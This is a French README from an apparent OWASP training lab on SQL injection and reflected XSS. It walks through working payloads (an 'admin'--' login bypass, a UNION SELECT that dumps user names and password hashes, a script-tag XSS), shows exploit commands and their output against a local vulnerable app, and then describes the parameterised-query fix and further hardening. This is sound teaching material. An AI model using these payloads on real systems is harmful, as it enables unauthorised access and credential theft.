# A03 — Injection (SQL et XSS)

> **[CWE-89](https://cwe.mitre.org/data/definitions/89.html) SQL Injection · [CWE-79](https://cwe.mitre.org/data/definitions/79.html) Cross-site Scripting**
>
> Version vulnérable : `http://127.0.0.1:5000/a03/vuln/` · version corrigée : `http://127.0.0.1:5000/a03/fixed/`
> Write-up détaillé : [`docs/writeups/a03.md`](../docs/writeups/a03.md)

## Principe

Quand une requête SQL est construite par **concaténation** de chaînes, l'entrée de
l'utilisateur peut fermer la chaîne SQL et ajouter sa propre logique. Même principe côté
HTML : un texte renvoyé sans échappement est interprété par le navigateur (XSS).

## Scénario d'attaque pas à pas

1. **Contournement d'authentification** — nom d'utilisateur `admin'--` :
   ```sql
   SELECT id, username, role FROM users
   WHERE username = 'admin'--' AND password_md5 = md5('x')
   ```
   tout ce qui suit `--` est un commentaire : la vérification du mot de passe disparaît.
2. **Exfiltration par UNION** — dans la recherche de produits :
   `zzz' UNION SELECT id, username || ':' || password_md5, 0 FROM users--`
   la table des utilisateurs s'affiche à la place des produits (et les empreintes MD5 se cassent avec A02).
3. **XSS réfléchi** — `/search?q=<script>alert(document.domain)</script>` : le script est renvoyé tel quel.
4. Les erreurs SQL sont affichées (`/search?q='`), ce qui guide l'attaquant.

```bash
python -m a03_sqli.exploit --target http://127.0.0.1:5000/a03/vuln
python -m redteam sqli-probe --url "http://127.0.0.1:5000/a03/vuln/search" --param q
```

## Preuve

Sortie réelle de l'exploit sur la **version vulnérable** (code de sortie `0`) :

```text
[A03] cible : http://127.0.0.1:5000/a03/vuln
  - POST /login username="admin'--" -> HTTP 200
  - GET /search?q=<UNION SELECT> -> HTTP 200
  - GET /search?q=<script> -> HTTP 200
==> EXPLOIT RÉUSSI — cible vulnérable
  * Contournement d'authentification : connecté en admin sans mot de passe (CWE-89)
  * UNION SELECT : table users exfiltrée (noms + empreintes MD5)
  * XSS réfléchi : la balise <script> est renvoyée telle quelle (CWE-79)
```

Même exploit sur la **version corrigée** (code de sortie `2`) :

```text
[A03] cible : http://127.0.0.1:5000/a03/fixed
  - POST /login username="admin'--" -> HTTP 403
  - GET /search?q=<UNION SELECT> -> HTTP 200
  - GET /search?q=<script> -> HTTP 200
==> EXPLOIT BLOQUÉ
```

Ces deux résultats sont vérifiés automatiquement à chaque push par
[`tests/test_exploits.py`](../tests/test_exploits.py).

## Correctif

Requêtes **paramétrées** (psycopg) : la requête et les données voyagent séparément,
l'entrée n'est jamais interprétée comme du SQL.

```python
conn.execute(
    "SELECT id, name, price FROM products WHERE name ILIKE %s ORDER BY id",
    (f"%{q}%",),
)
```

- le mot de passe est vérifié en Python avec bcrypt, plus dans la requête ;
- la sortie est échappée par Jinja (plus de `|safe`) et la CSP interdit les scripts inline ;
- erreurs génériques : aucun message SQL n'est renvoyé ;
- longueur de recherche bornée, limitation de débit du login.

## Ce qui reste à faire en production

- Compte de base de données à privilèges minimaux (lecture seule sur `products`, pas d'accès à `users` pour la recherche).
- ORM ou query builder pour éviter les requêtes écrites à la main ; revue de code ciblée sur `execute(f"...")` (règle Semgrep/Bandit en CI).
- WAF en complément (jamais en remplacement) et supervision des erreurs SQL (règle « injection » du collecteur).
- CSP stricte avec nonces sur tout le site.

## Fichiers

| Fichier | Rôle |
|---|---|
| [`vuln_app.py`](vuln_app.py) | application vulnérable (ne jamais réutiliser) |
| [`fixed_app.py`](fixed_app.py) | application corrigée (n'importe jamais le code vulnérable) |
| [`exploit.py`](exploit.py) | exploit reproductible : `0` = vulnérable, `2` = bloqué, `3` = cible refusée |
